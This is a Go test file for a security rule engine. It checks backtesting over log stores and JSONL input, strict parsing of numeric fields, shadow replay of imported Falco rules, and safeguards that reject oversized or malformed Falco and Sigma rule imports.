	rep, err := BacktestLogStore(context.Background(), engine, ls, "ws", BacktestOptions{})
	if err != nil {
		t.Fatalf("backtest empty page: %v", err)
	}
	if len(ls.queries) != 2 || ls.queries[1].Cursor != "c1" {
		t.Fatalf("empty continuation page did not advance: %+v", ls.queries)
	}
	if rep.EventsScanned != 1 || rep.TotalMatches != 1 || !rep.Partial {
		t.Fatalf("unexpected report: %+v", rep)
	}
	if len(rep.Warnings) != 2 || rep.Warnings[0] != "w1" || rep.Warnings[1] != "w2" {
		t.Fatalf("warnings not propagated: %+v", rep.Warnings)
	}

	repeated := &scriptedLogStore{pages: map[string]models.LogQueryResult{
		"":   {NextCursor: "c1"},
		"c1": {NextCursor: "c1"},
	}}
	rep, err = BacktestLogStore(context.Background(), engine, repeated, "ws", BacktestOptions{})
	if err != nil {
		t.Fatalf("repeated cursor backtest: %v", err)
	}
	if !rep.Truncated || rep.TruncatedReason != "repeated_cursor" {
		t.Fatalf("repeated cursor not flagged: %+v", rep)
	}

	cycle := &scriptedLogStore{pages: map[string]models.LogQueryResult{
		"":   {NextCursor: "c1"},
		"c1": {NextCursor: "c2"},
		"c2": {NextCursor: "c1"},
	}}
	rep, err = BacktestLogStore(context.Background(), engine, cycle, "ws", BacktestOptions{})
	if err != nil {
		t.Fatalf("cursor cycle: %v", err)
	}
	if !rep.Truncated || rep.TruncatedReason != "repeated_cursor" {
		t.Fatalf("cursor cycle not detected: %+v", rep)
	}

	maxPages := &scriptedLogStore{pages: map[string]models.LogQueryResult{
		"":   {NextCursor: "c1"},
		"c1": {NextCursor: "c2"},
	}}
	rep, err = BacktestLogStore(context.Background(), engine, maxPages, "ws", BacktestOptions{MaxPages: 2})
	if err != nil {
		t.Fatalf("max pages: %v", err)
	}
	if !rep.Truncated || rep.TruncatedReason != "max_pages" || len(maxPages.queries) != 2 {
		t.Fatalf("max pages wrong: %+v queries=%d", rep, len(maxPages.queries))
	}

	maxEvents := &scriptedLogStore{fallback: models.LogQueryResult{Events: []models.SecurityLogEvent{
		{ID: "1", Source: "syslog", Actor: "root", Timestamp: ts},
		{ID: "2", Source: "syslog", Actor: "root", Timestamp: ts},
	}}}
	rep, err = BacktestLogStore(context.Background(), engine, maxEvents, "ws", BacktestOptions{MaxEvents: 1})
	if err != nil {
		t.Fatalf("max events: %v", err)
	}
	if !rep.Truncated || rep.TruncatedReason != "max_events" || rep.EventsScanned != 1 {
		t.Fatalf("max events wrong: %+v", rep)
	}

	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	rep, err = BacktestLogStore(ctx, engine, &scriptedLogStore{}, "ws", BacktestOptions{})
	if !errors.Is(err, context.Canceled) || !rep.Partial {
		t.Fatalf("cancel semantics wrong: err=%v partial=%v", err, rep.Partial)
	}
}

func TestBacktestJSONL(t *testing.T) {
	engine := mustCompile(t,
		Rule{ID: "log", Title: "log", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}},
		Rule{ID: "rt", Title: "rt", Severity: models.SeverityHigh, Source: SourceRuntime, Condition: Condition{Field: "uid", Op: OpEq, Value: 0}},
	)
	ts := time.Now().UTC()
	var lines []string
	add := func(ev any) {
		b, _ := json.Marshal(ev)
		lines = append(lines, string(b))
	}
	add(models.SecurityLogEvent{ID: "l1", Source: "syslog", Actor: "root", HostID: "h1", Timestamp: ts, Message: "m1"})
	add(models.SecurityLogEvent{ID: "l2", Source: "audit", Actor: "root", HostID: "h1", Timestamp: ts})
	add(models.SecurityLogEvent{ID: "l3", Source: "ebpf", Actor: "root", HostID: "h2", Timestamp: ts, Fields: map[string]string{"uid": "0"}})
	add(models.SecurityLogEvent{ID: "l4", Source: "syslog", Actor: "root", HostID: "h2", Timestamp: ts, Message: "m4"})
	add(models.RuntimeEvent{ID: "r1", Kind: "exec", Comm: "x", UID: 0, HostID: "h3", Timestamp: ts})
	input := strings.Join(lines, "\n") + "\n"

	rep, err := BacktestJSONL(context.Background(), engine, strings.NewReader(input), BacktestOptions{AllowRuntimeEvents: false})
	if err != nil {
		t.Fatalf("BacktestJSONL: %v", err)
	}
	if rep.EventsScanned != 2 || rep.TotalMatches != 2 || rep.ParseErrors != 0 {
		t.Fatalf("unexpected jsonl report: %+v", rep)
	}
	if !summaryHitCount(rep.PerRule, "log", 2) || !summaryHitCount(rep.PerRule, "rt", 0) {
		t.Fatalf("per rule wrong: %+v", rep.PerRule)
	}

	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader(input), BacktestOptions{AllowRuntimeEvents: true, Source: "runtime"})
	if err != nil {
		t.Fatalf("BacktestJSONL runtime: %v", err)
	}
	if rep.EventsScanned != 2 || !summaryHitCount(rep.PerRule, "rt", 2) || !summaryHitCount(rep.PerRule, "log", 0) {
		t.Fatalf("runtime filter wrong: %+v", rep)
	}
	for _, rule := range rep.PerRule {
		if rule.RuleID == "rt" && len(rule.Samples) != 2 {
			t.Fatalf("samples wrong: %+v", rule.Samples)
		}
	}

	// Malformed line handling.
	badInput := "{bad}\n" + lines[0] + "\n"
	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader(badInput), BacktestOptions{})
	if err != nil {
		t.Fatalf("malformed jsonl error: %v", err)
	}
	if rep.ParseErrors != 1 || rep.EventsScanned != 1 || rep.Truncated {
		t.Fatalf("malformed jsonl report: %+v", rep)
	}
	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader("{badbadbad}\n"+lines[0]+"\n"), BacktestOptions{MaxMalformedBytes: 4})
	if err != nil {
		t.Fatalf("malformed limit error: %v", err)
	}
	if !rep.Truncated || rep.TruncatedReason != "malformed_input_limit" || rep.ParseErrors != 1 {
		t.Fatalf("malformed limit report: %+v", rep)
	}
	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader("{bad}\n{bad2}\n"+lines[0]+"\n"), BacktestOptions{MaxParseErrors: 1})
	if err != nil {
		t.Fatalf("parse error limit: %v", err)
	}
	if !rep.Truncated || rep.TruncatedReason != "malformed_input_limit" || rep.ParseErrors != 2 {
		t.Fatalf("parse error limit report: %+v", rep)
	}

	// MaxEvents exact vs exceeded.
	oneLine := lines[0] + "\n"
	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader(oneLine), BacktestOptions{MaxEvents: 1})
	if err != nil || rep.Truncated || rep.EventsScanned != 1 {
		t.Fatalf("exact max events wrong: %+v err=%v", rep, err)
	}
	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader(oneLine+oneLine), BacktestOptions{MaxEvents: 1})
	if err != nil || !rep.Truncated || rep.TruncatedReason != "max_events" || rep.EventsScanned != 1 {
		t.Fatalf("max events exceeded wrong: %+v err=%v", rep, err)
	}

	// Oversized line.
	oversized := strings.Repeat("x", MaxLineBytes+10) + "\n"
	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader(oversized), BacktestOptions{})
	if err != nil || !rep.Truncated || rep.TruncatedReason != "malformed_input_limit" || rep.ParseErrors != 1 {
		t.Fatalf("oversized line wrong: %+v err=%v", rep, err)
	}

	// Context cancellation.
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	rep, err = BacktestJSONL(ctx, engine, strings.NewReader(oneLine), BacktestOptions{})
	if !errors.Is(err, context.Canceled) || !rep.Partial {
		t.Fatalf("jsonl cancel wrong: err=%v partial=%v", err, rep.Partial)
	}

	// Sample cap and host summaries.
	var many []string
	for i := 0; i < 12; i++ {
		b, _ := json.Marshal(models.SecurityLogEvent{
			ID: "id" + itoa(i), Source: "syslog", Actor: "root", HostID: "h" + itoa(i), Timestamp: ts, Message: "message",
		})
		many = append(many, string(b))
	}
	rep, err = BacktestJSONL(context.Background(), engine, strings.NewReader(strings.Join(many, "\n")), BacktestOptions{MaxSamplesPerRule: 3})
	if err != nil {
		t.Fatalf("sample cap: %v", err)
	}
	if !summaryHitCount(rep.PerRule, "log", 12) || len(rep.PerRule[0].Samples) != 3 || rep.PerRule[0].DistinctHosts != 12 || len(rep.PerRule[0].HostIDs) != 12 {
		t.Fatalf("sample/host cap wrong: %+v", rep.PerRule[0])
	}
}

func TestUIDWrapperJSONDecode(t *testing.T) {
	line := []byte(`{"kind":"exec","comm":"bash","uid":0}`)
	dec, err := decodeJSONLEventLine(line)
	if err != nil || !dec.isRuntime || !dec.uidKnown || dec.rtEv.UID != 0 {
		t.Fatalf("explicit uid 0 not tracked: %+v err=%v", dec, err)
	}
	line = []byte(`{"kind":"exec","comm":"bash"}`)
	dec, err = decodeJSONLEventLine(line)
	if err != nil || !dec.isRuntime || dec.uidKnown || dec.rtEv.UID != 0 {
		t.Fatalf("missing uid mis-tracked: %+v err=%v", dec, err)
	}
}

func TestRuntimeNumericStrictUnsignedValidation(t *testing.T) {
	base := models.RuntimeEvent{Kind: "exec", Comm: "x"}
	view := &eventView{rtEv: &base, fields: map[string]string{"uid": "1.5", "pid": "-1", "ppid": "4294967296", "dest_port": "70000"}, hasFieldsMap: true}
	for _, field := range []string{"uid", "pid", "ppid", "dest_port"} {
		fv := view.lookup(field)
		if fv.Present || fv.Numeric {
			t.Fatalf("invalid %s must be absent and non-numeric: %+v", field, fv)
		}
	}
	validCases := []struct {
		field string
		raw   string
		want  uint64
	}{
		{"uid", " 1000 ", 1000},
		{"pid", "4294967294", 4294967294},
		{"ppid", "42", 42},
		{"dest_port", " 65535 ", 65535},
	}
	for _, tc := range validCases {
		got, ok := parseRuntimeUnsignedField(tc.field, tc.raw)
		if !ok || got != tc.want {
			t.Fatalf("parse %s %q = %d,%v want %d,true", tc.field, tc.raw, got, ok, tc.want)
		}
	}
	for _, tc := range []struct {
		field string
		raw   string
	}{
		{"uid", "1.5"},
		{"uid", "-1"},
		{"uid", "4294967296"},
		{"pid", "1.5"},
		{"ppid", "-1"},
		{"dest_port", "70000"},
		{"dest_port", "-1"},
	} {
		if v, ok := parseRuntimeUnsignedField(tc.field, tc.raw); ok {
			t.Fatalf("parse %s %q = %d,true want invalid", tc.field, tc.raw, v)
		}
	}

	rules := []Rule{
		{ID: "uid-root", Title: "root", Severity: models.SeverityHigh, Source: SourceRuntime, Condition: Condition{Field: "uid", Op: OpEq, Value: 0}},
		{ID: "pid-gt", Title: "pid", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "pid", Op: OpGt, Value: 0}},
		{ID: "port-gte", Title: "port", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "dest_port", Op: OpGte, Value: 443}},
	}
	engine := mustCompile(t, rules...)
	bad := engine.EvaluateRuntimeWithFields(base, map[string]string{"uid": "0.0", "pid": "-1", "dest_port": "70000"}, true)
	if len(bad) != 0 {
		t.Fatalf("invalid unsigned fields must not match: %v", ruleIDs(bad))
	}
	badLog := engine.EvaluateLog(models.SecurityLogEvent{Source: "ebpf", Category: "exec", Process: "x", Fields: map[string]string{"uid": "1.5", "pid": "4294967296", "dest_port": "70000"}})
	if hasRule(badLog, "pid-gt") || hasRule(badLog, "port-gte") {
		t.Fatalf("invalid numeric log fields must not match: %v", ruleIDs(badLog))
	}
	good := engine.EvaluateRuntimeWithFields(base, map[string]string{"uid": " 0 ", "pid": "123", "dest_port": "443"}, true)
	if !hasRule(good, "uid-root") || !hasRule(good, "pid-gt") || !hasRule(good, "port-gte") {
		t.Fatalf("strict valid numeric fields should match: %v", ruleIDs(good))
	}
}

func TestShadowReplayUIDAndHostContext(t *testing.T) {
	falcoYAML := `- rule: Root UID
  desc: root
  condition: user.uid = 0
  output: x
  priority: High
- rule: Host Context
  desc: host
  condition: container.id = host
  output: x
  priority: High
- rule: Container Context
  desc: container
  condition: container.id != host
  output: x
  priority: High
`
	imported, err := ImportFalcoYAML([]byte(falcoYAML))
	if err != nil || imported.Imported != 3 {
		t.Fatalf("falco import: %+v err=%v", imported, err)
	}
	ts := time.Now().UTC()
	events := []any{
		models.SecurityLogEvent{
			ID: "e1", HostID: "h1", Timestamp: ts, Source: "ebpf", Category: "priv_esc", Process: "evil",
			Fields: map[string]string{"kind": "priv_esc", "comm": "evil", "uid": " 1000 "},
		},
		models.SecurityLogEvent{
			ID: "e2", HostID: "h1", Timestamp: ts, Source: "ebpf", Category: "file_open", Process: "cat",
			Fields: map[string]string{"kind": "file_open", "comm": "cat", "uid": "1000", "file_path": "/run/docker.sock", "container_id": "abcdef123456", "host_context": "true"},
		},
		models.RuntimeEvent{
			ID: "e3", HostID: "h1", Timestamp: ts, Kind: "file_open", Comm: "cat", FilePath: "/run/docker.sock", ContainerID: "host", UID: 1000,
		},
	}
	var buf bytes.Buffer
	for _, ev := range events {
		b, err := json.Marshal(ev)
		if err != nil {
			t.Fatalf("marshal: %v", err)
		}
		buf.Write(b)
		buf.WriteByte('\n')
	}
	report, err := ShadowReplayJSONL(context.Background(), imported.Rules, &buf, ShadowReplayOptions{MaxEvents: 10})
	if err != nil {
		t.Fatalf("ShadowReplayJSONL: %v", err)
	}
	if report.EventsScanned != 3 || report.FalcoMatchedEvents != 2 || report.BuiltinMatchedEvents != 0 {
		t.Fatalf("unexpected match report: %+v", report)
	}
	if !summaryHitCount(report.PerFalcoRule, "falco-host-context", 2) || !summaryHitCount(report.PerFalcoRule, "falco-container-context", 0) || !summaryHitCount(report.PerFalcoRule, "falco-root-uid", 0) {
		t.Fatalf("unexpected falco summaries: %+v", report.PerFalcoRule)
	}
	if report.AttackGraphContext.DistinctContainers != 0 {
		t.Fatalf("host-context events must not be counted as containers: %+v", report.AttackGraphContext)
	}
	uid, known := parseLogEventUID(map[string]string{"uid": " 1000 "})
	if !known || uid != 1000 {
		t.Fatalf("trimmed uid parse = %d,%v", uid, known)
	}
	if _, known := parseLogEventUID(map[string]string{"uid": "-1"}); known || logEventUIDKnown(map[string]string{"uid": "1.5"}) {
		t.Fatal("invalid uid must not be known")
	}
	normalized := models.RuntimeEvent{ContainerID: " host "}
	normalizeBuiltinRuntimeEvent(&normalized, nil)
	if normalized.ContainerID != "" {
		t.Fatalf("host sentinel not normalized: %q", normalized.ContainerID)
	}
	normalized = models.RuntimeEvent{ContainerID: "abcdef123456"}
	normalizeBuiltinRuntimeEvent(&normalized, map[string]string{"host_context": "true"})
	if normalized.ContainerID != "" {
		t.Fatalf("host_context event container not normalized: %q", normalized.ContainerID)
	}
}

func TestStoredRuntimeSourceIsNotTrusted(t *testing.T) {
	engine := mustCompile(t,
		Rule{ID: "log-root", Title: "log", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}},
		Rule{ID: "rt-root", Title: "rt", Severity: models.SeverityHigh, Source: SourceRuntime, Condition: Condition{Field: "uid", Op: OpEq, Value: 0}},
	)
	ts := time.Now().UTC()
	ev := models.SecurityLogEvent{
		ID: "stored-runtime", Source: "runtime", Actor: "root", Timestamp: ts,
		Fields: map[string]string{"uid": "0", "kind": "exec", "comm": "x"},
	}
	ls := &scriptedLogStore{fallback: models.LogQueryResult{Events: []models.SecurityLogEvent{ev}}}
	rep, err := BacktestLogStore(context.Background(), engine, ls, "ws", BacktestOptions{AllowRuntimeEvents: true})
	if err != nil {
		t.Fatalf("BacktestLogStore: %v", err)
	}
	if rep.EventsScanned != 1 || !summaryHitCount(rep.PerRule, "log-root", 1) || !summaryHitCount(rep.PerRule, "rt-root", 0) {
		t.Fatalf("stored runtime source must not be trusted runtime: %+v", rep)
	}

	imported, err := ImportFalcoYAML([]byte("- rule: Root\n  desc: x\n  condition: user.uid = 0\n  output: x\n  priority: High\n"))
	if err != nil {
		t.Fatalf("falco import: %v", err)
	}
	line, _ := json.Marshal(ev)
	shadow, err := ShadowReplayJSONL(context.Background(), imported.Rules, bytes.NewReader(append(line, '\n')), ShadowReplayOptions{})
	if err != nil {
		t.Fatalf("ShadowReplayJSONL: %v", err)
	}
	if shadow.EventsScanned != 0 || shadow.NonRuntimeSkipped != 1 || shadow.FalcoMatchedEvents != 0 {
		t.Fatalf("stored runtime source must be skipped by shadow replay: %+v", shadow)
	}

	bt, err := BacktestJSONL(context.Background(), engine, bytes.NewReader(append(line, '\n')), BacktestOptions{AllowRuntimeEvents: true, Source: "runtime"})
	if err != nil {
		t.Fatalf("BacktestJSONL: %v", err)
	}
	if bt.EventsScanned != 0 || bt.TotalMatches != 0 {
		t.Fatalf("stored runtime source must not satisfy runtime query alias: %+v", bt)
	}
}

func TestJSONLHostAndTimeFilters(t *testing.T) {
	engine := mustCompile(t,
		Rule{ID: "log-root", Title: "log", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}},
		Rule{ID: "rt-root", Title: "rt", Severity: models.SeverityHigh, Source: SourceRuntime, Condition: Condition{Field: "uid", Op: OpEq, Value: 0}},
	)
	since := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	until := since.Add(time.Hour)
	logIn := models.SecurityLogEvent{ID: "log-in", HostID: "h1", Hostname: "host1", Timestamp: since, Source: "syslog", Actor: "root"}
	logInEnd := models.SecurityLogEvent{ID: "log-in-end", HostID: "h1", Hostname: "host1", Timestamp: until, Source: "syslog", Actor: "root"}
	logBefore := models.SecurityLogEvent{ID: "log-before", HostID: "h1", Timestamp: since.Add(-time.Nanosecond), Source: "syslog", Actor: "root"}
	logAfter := models.SecurityLogEvent{ID: "log-after", HostID: "h1", Timestamp: until.Add(time.Nanosecond), Source: "syslog", Actor: "root"}
	logOtherHost := models.SecurityLogEvent{ID: "log-other-host", HostID: "h2", Timestamp: since, Source: "syslog", Actor: "root"}
	logZero := models.SecurityLogEvent{ID: "log-zero", HostID: "h1", Source: "syslog", Actor: "root"}
	rtIn := models.RuntimeEvent{ID: "rt-in", HostID: "h1", Timestamp: since, Kind: "exec", Comm: "bash", UID: 0}
	rtOtherHost := models.RuntimeEvent{ID: "rt-other", HostID: "h2", Timestamp: since, Kind: "exec", Comm: "bash", UID: 0}
	rtZero := models.RuntimeEvent{ID: "rt-zero", HostID: "h1", Kind: "exec", Comm: "bash", UID: 0}
	var lines []string
	for _, ev := range []any{logIn, logInEnd, logBefore, logAfter, logOtherHost, logZero, rtIn, rtOtherHost, rtZero} {
		b, err := json.Marshal(ev)
		if err != nil {
			t.Fatalf("marshal: %v", err)
		}
		lines = append(lines, string(b))
	}
	input := strings.Join(lines, "\n") + "\n"
	bt, err := BacktestJSONL(context.Background(), engine, strings.NewReader(input), BacktestOptions{
		HostID: "h1", Since: since, Until: until, AllowRuntimeEvents: true, MaxEvents: 100,
	})
	if err != nil {
		t.Fatalf("BacktestJSONL filters: %v", err)
	}
	if bt.EventsScanned != 3 || !summaryHitCount(bt.PerRule, "log-root", 2) || !summaryHitCount(bt.PerRule, "rt-root", 1) {
		t.Fatalf("BacktestJSONL filter result wrong: %+v", bt)
	}

	imported, err := ImportFalcoYAML([]byte("- rule: Exec\n  desc: x\n  condition: evt.type = execve\n  output: x\n  priority: High\n"))
	if err != nil {
		t.Fatalf("falco import: %v", err)
	}
	shadowLogIn := models.SecurityLogEvent{ID: "log-in", HostID: "h1", Hostname: "host1", Timestamp: since, Source: "ebpf", Category: "exec", Process: "bash", Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "0"}}
	shadowLogInEnd := models.SecurityLogEvent{ID: "log-in-end", HostID: "h1", Hostname: "host1", Timestamp: until, Source: "ebpf", Category: "exec", Process: "bash", Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "0"}}
	shadowLogBefore := models.SecurityLogEvent{ID: "log-before", HostID: "h1", Timestamp: since.Add(-time.Nanosecond), Source: "ebpf", Category: "exec", Process: "bash", Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "0"}}
	shadowLogAfter := models.SecurityLogEvent{ID: "log-after", HostID: "h1", Timestamp: until.Add(time.Nanosecond), Source: "ebpf", Category: "exec", Process: "bash", Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "0"}}
	shadowLogOtherHost := models.SecurityLogEvent{ID: "log-other-host", HostID: "h2", Timestamp: since, Source: "ebpf", Category: "exec", Process: "bash", Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "0"}}
	shadowLogZero := models.SecurityLogEvent{ID: "log-zero", HostID: "h1", Source: "ebpf", Category: "exec", Process: "bash", Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "0"}}
	var shadowLines []string
	for _, ev := range []any{shadowLogIn, shadowLogInEnd, shadowLogBefore, shadowLogAfter, shadowLogOtherHost, shadowLogZero, rtIn, rtOtherHost, rtZero} {
		shadowLines = append(shadowLines, mustJSONLine(t, ev))
	}
	shadowInput := strings.Join(shadowLines, "\n") + "\n"
	shadow, err := ShadowReplayJSONL(context.Background(), imported.Rules, strings.NewReader(shadowInput), ShadowReplayOptions{
		HostID: "h1", Since: since, Until: until, MaxEvents: 100,
	})
	if err != nil {
		t.Fatalf("ShadowReplayJSONL filters: %v", err)
	}
	if shadow.EventsScanned != 3 || shadow.FalcoMatchedEvents != 3 || shadow.FalcoTotalHits != 3 {
		t.Fatalf("ShadowReplayJSONL filter result wrong: %+v", shadow)
	}
	zeroLines := strings.Join([]string{mustJSONLine(t, shadowLogZero), mustJSONLine(t, shadowLogIn)}, "\n") + "\n"
	shadow, err = ShadowReplayJSONL(context.Background(), imported.Rules, strings.NewReader(zeroLines), ShadowReplayOptions{
		HostID: "h1", Until: until, MaxEvents: 100,
	})
	if err != nil {
		t.Fatalf("ShadowReplayJSONL until-only: %v", err)
	}
	if shadow.EventsScanned != 1 || shadow.FalcoMatchedEvents != 1 {
		t.Fatalf("zero timestamp must be skipped when Until is set: %+v", shadow)
	}
}

func mustJSONLine(t *testing.T, ev any) string {
	t.Helper()
	b, err := json.Marshal(ev)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	return string(b)
}

func TestFalcoAppendFidelity(t *testing.T) {
	validMacro := `- macro: m
  condition: evt.type = execve
- macro: m
  append: true
  condition: or proc.name = bash
- rule: R
  desc: x
  condition: m
  output: x
  priority: High
`
	res, err := ImportFalcoYAML([]byte(validMacro))
	if err != nil || res.Imported != 1 || res.MacrosCount != 1 {
		t.Fatalf("valid macro append: %+v err=%v", res, err)
	}
	eng := mustCompile(t, res.Rules...)
	if !hasRule(eng.EvaluateRuntime(models.RuntimeEvent{Kind: "net_connect", Comm: "bash"}), "falco-r") {
		t.Fatal("explicit or macro append must compose with or")
	}
	if hasRule(eng.EvaluateRuntime(models.RuntimeEvent{Kind: "net_connect", Comm: "sh"}), "falco-r") {
		t.Fatal("macro append should not match unrelated event")
	}

	invalidMacro := `- macro: m
  condition: evt.type = execve
- macro: m
  append: true
  condition: proc.name = bash
- rule: R
  desc: x
  condition: m
  output: x
  priority: High
`
	res, err = ImportFalcoYAML([]byte(invalidMacro))
	if err != nil {
		t.Fatalf("invalid macro append import err: %v", err)
	}
	if res.Imported != 0 || res.Skipped != 1 || !hasDiagnosticCode(res.Diagnostics, "unsupported_falco_append") {
		t.Fatalf("macro append without connector must fail closed: %+v", res)
	}

	validRule := `- rule: R
  desc: x
  condition: proc.name = bash
  output: x
  priority: High
- rule: R
  append: true
  condition: or proc.name = sh
`
	res, err = ImportFalcoYAML([]byte(validRule))
	if err != nil || res.Imported != 1 {
		t.Fatalf("valid rule append: %+v err=%v", res, err)
	}
	eng = mustCompile(t, res.Rules...)
	if !hasRule(eng.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "bash"}), "falco-r") || !hasRule(eng.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "sh"}), "falco-r") {
		t.Fatal("explicit or rule append must extend condition")
	}
	if hasRule(eng.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "cat"}), "falco-r") {
		t.Fatal("rule append matched unrelated comm")
	}

	invalidRule := `- rule: R
  desc: x
  condition: proc.name = bash
  output: x
  priority: High
- rule: R
  append: true
  condition: proc.name = sh
  output: x
  priority: High
`
	res, err = ImportFalcoYAML([]byte(invalidRule))
	if err != nil {
		t.Fatalf("invalid rule append import err: %v", err)
	}
	if res.Imported != 0 || res.Skipped != 1 || !hasDiagnosticCode(res.Diagnostics, "unsupported_falco_append") {
		t.Fatalf("rule append without connector must fail closed: %+v", res)
	}

	payload := strings.Repeat("a", 3500)
	var big strings.Builder
	big.WriteString("- macro: m\n  condition: proc.name = \"")
	big.WriteString(payload)
	big.WriteString("\"\n")
	for i := 0; i < 10; i++ {
		big.WriteString("- macro: m\n  append: true\n  condition: or proc.name = \"")
		big.WriteString(payload)
		big.WriteString("\"\n")
	}
	big.WriteString("- rule: R\n  desc: x\n  condition: m\n  output: x\n  priority: High\n")
	res, err = ImportFalcoYAML([]byte(big.String()))
	if err != nil {
		t.Fatalf("oversized macro append import err: %v", err)
	}
	if res.Imported != 0 || res.Skipped != 1 || !hasDiagnosticCode(res.Diagnostics, "expanded_byte_limit") {
		t.Fatalf("oversized macro append must fail closed: %+v", res)
	}

	big.Reset()
	big.WriteString("- rule: R\n  desc: x\n  condition: proc.name = \"")
	big.WriteString(payload)
	big.WriteString("\"\n  output: x\n  priority: High\n")
	for i := 0; i < 10; i++ {
		big.WriteString("- rule: R\n  append: true\n  condition: or proc.name = \"")
		big.WriteString(payload)
		big.WriteString("\"\n")
	}
	res, err = ImportFalcoYAML([]byte(big.String()))
	if err != nil {
		t.Fatalf("oversized rule append import err: %v", err)
	}
	if res.Imported != 0 || res.Skipped != 1 || !hasDiagnosticCode(res.Diagnostics, "expanded_byte_limit") {
		t.Fatalf("oversized rule append must fail closed: %+v", res)
	}
}

func TestFalcoOrphanAndMetadataAppendRejections(t *testing.T) {
	orphanRule := `- rule: R
  append: true
  condition: or proc.name = sh
`
	res, err := ImportFalcoYAML([]byte(orphanRule))
	if err != nil {
		t.Fatalf("orphan rule append import err: %v", err)
	}
	if res.Imported != 0 || len(res.Rules) != 0 || res.Skipped != 1 || !hasDiagnosticCode(res.Diagnostics, "unsupported_falco_append") {
		t.Fatalf("orphan rule append must be rejected: %+v", res)
	}

	orphanMacro := `- macro: m
  append: true
  condition: or proc.name = sh
`
	res, err = ImportFalcoYAML([]byte(orphanMacro))
	if err != nil {
		t.Fatalf("orphan macro append import err: %v", err)
	}
	if res.MacrosCount != 0 || !hasDiagnosticCode(res.Diagnostics, "unsupported_falco_append") {
		t.Fatalf("orphan macro append must be rejected: %+v", res)
	}

	orphanList := `- list: l
  append: true
  items: [bash]
`
	res, err = ImportFalcoYAML([]byte(orphanList))
	if err != nil {
		t.Fatalf("orphan list append import err: %v", err)
	}
	if res.ListsCount != 0 || !hasDiagnosticCode(res.Diagnostics, "unsupported_falco_append") {
		t.Fatalf("orphan list append must be rejected: %+v", res)
	}

	disabledAppend := `- rule: R
  desc: x
  condition: proc.name = bash
  output: x
  priority: High
- rule: R
  append: true
  enabled: false
  condition: and proc.name = sh
`
	res, err = ImportFalcoYAML([]byte(disabledAppend))
	if err != nil {
		t.Fatalf("metadata rule append import err: %v", err)
	}
	if res.Imported != 0 || len(res.Rules) != 0 || res.Skipped != 1 || !hasDiagnosticCode(res.Diagnostics, "unsupported_falco_append") {
		t.Fatalf("rule append with metadata must fail closed: %+v", res)
	}

	existing := strings.Repeat("a", 100)
	connector := "and"
	restLen := MaxFalcoExpandedBytes - len(existing) - len(connector) - 6
	composed, err := composeFalcoAppendCondition(existing, strings.Repeat("b", restLen), connector)
	if err != nil || len(composed) != MaxFalcoExpandedBytes {
		t.Fatalf("exact max append boundary rejected: len=%d err=%v", len(composed), err)
	}
	_, err = composeFalcoAppendCondition(existing, strings.Repeat("b", restLen+1), connector)
	if errorCode(err) != "expanded_byte_limit" {
		t.Fatalf("append boundary overflow not rejected exactly: %v", err)
	}
}

func hasDiagnosticCode(diags []Diagnostic, code string) bool {
	for _, d := range diags {
		if d.Code == code && d.Severity == "error" {
			return true
		}
	}
	return false
}

func TestSigmaBudgetSharedAcrossSelectionsAndConditions(t *testing.T) {
	var values strings.Builder
	for i := 0; i < MaxClausesPerRule+1; i++ {
		values.WriteString("      - 'v" + itoa(i) + "'\n")
	}
	raw := "title: Unused Big\nlogsource:\n  category: process_creation\ndetection:\n  unused:\n    Image|contains:\n" + values.String() + "  small:\n    Image: 'bash'\n  condition: small\n"
	res, err := ImportSigmaYAML([]byte(raw))
	if err != nil {
		t.Fatalf("ImportSigmaYAML: %v", err)
	}
	if res.Imported != 0 || res.Skipped != 1 || !hasDiagnosticCode(res.Diagnostics, "clause_limit") {
		t.Fatalf("unreferenced oversized selection must charge clause budget: %+v", res)
	}

	var node yaml.Node
	if err := yaml.Unmarshal([]byte("a: x\nb:\n  - y\n  - z\n"), &node); err != nil {
		t.Fatalf("yaml node: %v", err)
	}
	budget := &sigmaBudget{}
	cond, err := buildSigmaMappingSelection(node.Content[0], budget)
	if err != nil || cond.Field == "" && cond.All == nil {
		t.Fatalf("build selection: %+v err=%v", cond, err)
	}
	if budget.steps != 4 || budget.clauses != 5 {
		t.Fatalf("budget accounting steps=%d clauses=%d want 4/5", budget.steps, budget.clauses)
	}
	if _, err := buildSigmaMappingSelection(node.Content[0], &sigmaBudget{steps: MaxSigmaWorkSteps}); errorCode(err) != "work_limit_exceeded" {
		t.Fatalf("step budget must fail before building selection: %v", err)
	}
	if _, err := buildSigmaMappingSelection(node.Content[0], &sigmaBudget{clauses: MaxClausesPerRule}); errorCode(err) != "clause_limit" {
		t.Fatalf("clause budget must fail before building selection: %v", err)
	}

	selections := make(map[string]Condition, MaxSigmaWorkSteps+100)
	for i := 0; i < MaxSigmaWorkSteps+100; i++ {
		selections["sel"+itoa(i)] = Condition{Field: "message", Op: OpContains, Value: "x"}
	}
	_, err = parseSigmaCondition("1 of zz*", selections, &sigmaBudget{})
	if errorCode(err) != "work_limit_exceeded" {
		t.Fatalf("pattern candidate scan must charge work steps: %v", err)
	}
}

